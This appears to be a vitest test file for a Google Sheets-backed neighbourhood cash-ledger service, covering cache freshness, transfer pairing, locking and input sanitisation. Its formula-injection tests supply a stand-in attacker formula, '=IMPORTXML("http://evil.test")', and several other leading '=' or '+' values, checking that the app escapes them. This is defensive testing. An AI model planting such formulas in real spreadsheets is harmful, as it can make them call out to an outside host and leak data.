import { describe, expect, it } from "vitest";
import { http, HttpResponse } from "msw";
import {
  BlankRowError,
  ValidationError,
  VerificationError,
} from "@/lib/server/errors";
import {
  createBook,
  createHousehold,
  createTransaction,
  createTransfer,
  deleteTransaction,
  getTransferStatuses,
  updateTransaction,
} from "@/lib/sheets/service";
import { FakeSpreadsheet } from "../helpers/fake-sheets";
import {
  ACTOR,
  BOOK_DANSOS,
  BOOK_RT,
  auditRows,
  createHarness,
  seedSpreadsheet,
  server,
  testId,
} from "../helpers/sheets-fixture";

function appends(harness: ReturnType<typeof createHarness>, tab: string) {
  return harness.fake.calls.filter(
    (call) => call.method === "POST" && call.range === `'${tab}'!A1`,
  );
}

describe("fresh reads inside the write lock (B2/T3)", () => {
  it("ignores a stale cached read and appends below the real last row", async () => {
    const harness = createHarness();

    // Warm the 60-second cache.
    await harness.deps.ledgers.read("KAS RT");

    // Another device appends a row after the cache was filled.
    harness.fake.sheets
      .get("KAS RT")!
      .rows.push(["03/12/2026", "Dari perangkat lain", 1000, 0, 12434800, testId("other-id")]);

    const result = await createTransaction(harness.deps, ACTOR, {
      id: crypto.randomUUID(),
      bookId: BOOK_RT,
      type: "in",
      date: "2026-12-02",
      description: "Setelah baris lain",
      amount: 500,
    });

    // Row 5, not the stale row 4; the formula points at the row above.
    expect(result.rowNumber).toBe(5);
    expect(result.balance).toBe(12435300);
    const body = appends(harness, "KAS RT")[0].body as { values: unknown[][] };
    expect(body.values[0][4]).toBe("=E4+C5-D5");
  });

  it("numbers two back-to-back writes correctly with a warm cache", async () => {
    const harness = createHarness();

    const first = await createTransaction(harness.deps, ACTOR, {
      id: crypto.randomUUID(),
      bookId: BOOK_RT,
      type: "in",
      date: "2026-12-02",
      description: "Pertama",
      amount: 1000,
    });
    const second = await createTransaction(harness.deps, ACTOR, {
      id: crypto.randomUUID(),
      bookId: BOOK_RT,
      type: "in",
      date: "2026-12-02",
      description: "Kedua",
      amount: 2000,
    });

    expect(first.rowNumber).toBe(4);
    expect(second.rowNumber).toBe(5);
    expect(second.balance).toBe(12436800);
    const bodies = appends(harness, "KAS RT").map(
      (call) => (call.body as { values: unknown[][] }).values[0][4],
    );
    expect(bodies).toEqual(["=E3+C4-D4", "=E4+C5-D5"]);
  });
});

describe("write decisions do not trust the AUDIT cache (B2)", () => {
  it("still refuses to edit a transfer that appeared after the cache was filled", async () => {
    const seed = seedSpreadsheet();
    seed["KAS RT"].rows.push([
      "02/12/2026",
      "Sisi transfer",
      0,
      1000,
      12432800,
      testId("paired-id"),
    ]);
    const harness = createHarness(new FakeSpreadsheet(seed));

    // Warm the AUDIT cache while it is still empty.
    await harness.deps.audit.list();

    // Another process records the pairing.
    harness.fake.sheets.get("AUDIT")!.rows.push([
      "2026-12-02T03:00:00.000Z",
      "bendahara@example.com",
      "transfer",
      "group-1",
      "transfer_pending",
      "pasangan",
      "",
      JSON.stringify({
        keluar: { id: testId("paired-id"), tab: "KAS RT", bookId: BOOK_RT },
        masuk: { id: "other-side", tab: "KAS DANSOS", bookId: BOOK_DANSOS },
        nominal: 1000,
        tanggal: "2026-12-02",
      }),
    ]);
    // The counterpart row really exists, so this is a genuine pair.
    harness.fake.sheets
      .get("KAS DANSOS")!
      .rows.push(["2026-12-02", "Sisi masuk", 1000, 0, 10569000, "other-side"]);

    await expect(
      updateTransaction(harness.deps, ACTOR, {
        id: testId("paired-id"),
        bookId: BOOK_RT,
        type: "out",
        date: "2026-12-02",
        description: "Coba edit transfer",
        amount: 1000,
      }),
    ).rejects.toBeInstanceOf(ValidationError);
  });
});

describe("formula injection (T1)", () => {
  it("stores a description beginning with = or + as text", async () => {
    const harness = createHarness();

    await createTransaction(harness.deps, ACTOR, {
      id: testId("inject-1"),
      bookId: BOOK_RT,
      type: "in",
      date: "2026-12-02",
      description: '=IMPORTXML("http://evil.test")',
      amount: 1000,
    });
    await createTransaction(harness.deps, ACTOR, {
      id: testId("inject-2"),
      bookId: BOOK_RT,
      type: "in",
      date: "2026-12-02",
      description: "+1",
      amount: 1000,
    });

    const rows = harness.fake.sheets.get("KAS RT")!.rows;
    expect(rows[3][1]).toBe('\'=IMPORTXML("http://evil.test")');
    expect(rows[4][1]).toBe("'+1");
  });

  it("sanitises AUDIT old/new values too", async () => {
    const seed = seedSpreadsheet();
    seed["KAS RT"].rows.push([
      "02/12/2026",
      "=SUM(A1:A9)",
      1000,
      0,
      12434800,
      testId("danger-id"),
    ]);
    const harness = createHarness(new FakeSpreadsheet(seed));

    await updateTransaction(harness.deps, ACTOR, {
      id: testId("danger-id"),
      bookId: BOOK_RT,
      type: "in",
      date: "2026-12-02",
      description: "Teks biasa",
      amount: 1000,
    });

    const audit = auditRows(harness.fake);
    const descriptionRow = audit.find((row) => row[5] === "Nama Kegiatan");
    expect(descriptionRow?.[6]).toBe("'=SUM(A1:A9)");
    expect(descriptionRow?.[7]).toBe("Teks biasa");
  });

  it("sanitises book and household names", async () => {
    const harness = createHarness();
    await createBook(harness.deps, ACTOR, {
      name: "=Kas Jahat",
      tab: "KAS JAHAT",
    });
    await createHousehold(harness.deps, ACTOR, {
      houseNo: "=1+1",
      headName: "+Budi",
    });

    const bookRows = harness.fake.sheets.get("BUKU")!.rows;
    expect(bookRows.at(-1)?.[1]).toBe("'=Kas Jahat");
    const kkRows = harness.fake.sheets.get("KK")!.rows;
    expect(kkRows.at(-1)?.[1]).toBe("'=1+1");
    expect(kkRows.at(-1)?.[2]).toBe("'+Budi");
  });
});

describe("dates are written as ISO (M4)", () => {
  it("writes yyyy-mm-dd, not dd/mm/yyyy", async () => {
    const harness = createHarness();
    await createTransaction(harness.deps, ACTOR, {
      id: crypto.randomUUID(),
      bookId: BOOK_RT,
      type: "in",
      date: "2026-12-02",
      description: "Tanggal ISO",
      amount: 1000,
    });
    const body = appends(harness, "KAS RT")[0].body as { values: unknown[][] };
    expect(body.values[0][0]).toBe("2026-12-02");
  });
});

describe("blank rows and selective balance rewrites (M2)", () => {
  it("blocks writes when a blank row splits the ledger", async () => {
    const seed = seedSpreadsheet();
    seed["KAS RT"].rows.push([], ["05/12/2026", "Setelah kosong", 1000, 0, 12434800, testId("x-id")]);
    const harness = createHarness(new FakeSpreadsheet(seed));

    await expect(
      createTransaction(harness.deps, ACTOR, {
        id: crypto.randomUUID(),
        bookId: BOOK_RT,
        type: "in",
        date: "2026-12-02",
        description: "Tidak boleh",
        amount: 1000,
      }),
    ).rejects.toBeInstanceOf(BlankRowError);
  });

  it("writes no Saldo cell when only the description changes", async () => {
    const seed = seedSpreadsheet();
    seed["KAS RT"].rows.push([
      "02/12/2026",
      "Awal",
      100000,
      0,
      12533800,
      testId("desc-id"),
    ]);
    const harness = createHarness(new FakeSpreadsheet(seed));

    await updateTransaction(harness.deps, ACTOR, {
      id: testId("desc-id"),
      bookId: BOOK_RT,
      type: "in",
      date: "2026-12-02",
      description: "Keterangan baru",
      amount: 100000,
    });

    const eWrites = harness.fake.calls.filter(
      (call) => call.method === "PUT" && call.range?.includes("!E"),
    );
    expect(eWrites).toHaveLength(0);
  });

  it("rewrites only the Saldo cells whose value changes", async () => {
    const seed = seedSpreadsheet();
    seed["KAS RT"].rows.push(
      ["02/12/2026", "Awal", 100000, 0, 12533800, testId("edit-id")],
      ["03/12/2026", "Berikutnya", 500, 0, 12534300, testId("after-id")],
    );
    const harness = createHarness(new FakeSpreadsheet(seed));

    await updateTransaction(harness.deps, ACTOR, {
      id: testId("edit-id"),
      bookId: BOOK_RT,
      type: "in",
      date: "2026-12-02",
      description: "Awal",
      amount: 250000,
    });

    const eWrites = harness.fake.calls.filter(
      (call) => call.method === "PUT" && call.range?.includes("!E"),
    );
    // One contiguous group covering rows 4..5, not a blind full-column range.
    expect(eWrites).toHaveLength(1);
    expect(eWrites[0].range).toBe("'KAS RT'!E4:E5");
  });
});

describe("transfer pairing survives a failed verification (M1)", () => {
  it("keeps both rows linked and deletable when the second side fails", async () => {
    const harness = createHarness();
    const outId = crypto.randomUUID();
    const inId = crypto.randomUUID();
    // First Saldo read (source) passes, second (destination) fails.
    harness.fake.verificationFailOnCall = 2;

    await expect(
      createTransfer(harness.deps, ACTOR, {
        outId,
        inId,
        sourceBookId: BOOK_RT,
        destinationBookId: BOOK_DANSOS,
        date: "2026-12-02",
        description: "Gagal di sisi kedua",
        amount: 1000,
      }),
    ).rejects.toBeInstanceOf(VerificationError);

    const pair = await harness.deps.audit.findTransferPair(outId);
    expect(pair).not.toBeNull();
    expect(pair?.status).toBe("pending");
    expect(pair?.masuk.id).toBe(inId);

    const statuses = await getTransferStatuses(harness.deps);
    expect(statuses.get(outId)).toMatchObject({
      complete: true,
      deletable: true,
      otherBookName: "Kas DANSOS",
    });

    const deleted = await deleteTransaction(harness.deps, ACTOR, {
      id: outId,
      bookId: BOOK_RT,
    });
    expect(deleted.deleted.sort()).toEqual([outId, inId].sort());
    expect(
      harness.fake.sheets.get("KAS RT")!.rows.some((row) => row[5] === outId),
    ).toBe(false);
    expect(
      harness.fake.sheets.get("KAS DANSOS")!.rows.some((row) => row[5] === inId),
    ).toBe(false);
  });

  it("can clean up a half-written transfer when the second append fails", async () => {
    const harness = createHarness();
    const outId = crypto.randomUUID();
    const inId = crypto.randomUUID();

    // Let the source append through, fail the destination append.
    server.use(
      http.post("https://sheets.googleapis.com/*", ({ request }) => {
        const url = new URL(request.url);
        const path = decodeURIComponent(url.pathname);
        if (
          path.includes("'KAS DANSOS'!A1") &&
          url.searchParams.has("valueInputOption")
        ) {
          return HttpResponse.json({ error: "boom" }, { status: 500 });
        }
        return harness.fake.respond(request);
      }),
    );

    await expect(
      createTransfer(harness.deps, ACTOR, {
        outId,
        inId,
        sourceBookId: BOOK_RT,
        destinationBookId: BOOK_DANSOS,
        date: "2026-12-02",
        description: "Gagal di append kedua",
        amount: 1000,
      }),
    ).rejects.toThrow();

    const statuses = await getTransferStatuses(harness.deps);
    expect(statuses.get(outId)).toMatchObject({
      complete: false,
      deletable: true,
    });

    const deleted = await deleteTransaction(harness.deps, ACTOR, {
      id: outId,
      bookId: BOOK_RT,
    });
    expect(deleted.deleted).toEqual([outId]);
    expect(
      harness.fake.sheets.get("KAS RT")!.rows.some((row) => row[5] === outId),
    ).toBe(false);
  });

  it("marks a transfer undeletable when the pair is no longer last", async () => {
    const harness = createHarness();
    const outId = crypto.randomUUID();
    const inId = crypto.randomUUID();
    await createTransfer(harness.deps, ACTOR, {
      outId,
      inId,
      sourceBookId: BOOK_RT,
      destinationBookId: BOOK_DANSOS,
      date: "2026-12-02",
      description: "Transfer",
      amount: 1000,
    });
    harness.fake.sheets
      .get("KAS DANSOS")!
      .rows.push(["04/12/2026", "Setelah", 0, 1000, 11067000, testId("later-id")]);

    const statuses = await getTransferStatuses(harness.deps);
    expect(statuses.get(inId)).toMatchObject({
      deletable: false,
      otherBookName: "Kas RT",
    });
  });
});

describe("BUKU and KK mutations take the lock (M3)", () => {
  it("locks book creation and household creation", async () => {
    const harness = createHarness();
    await createBook(harness.deps, ACTOR, { name: "Kas Pendidikan" });
    await createHousehold(harness.deps, ACTOR, {
      houseNo: "Blok Z No. 9",
      headName: "Rina",
    });

    const acquires = harness.timeline.filter(
      (event) =>
        event.startsWith("lock:acquire:") &&
        (event.includes(":book:") || event.includes(":kk:")),
    );
    expect(acquires).toHaveLength(2);
    const releases = harness.timeline.filter(
      (event) =>
        event.startsWith("lock:release:") &&
        (event.includes(":book:") || event.includes(":kk:")),
    );
    expect(releases).toHaveLength(2);
  });
});
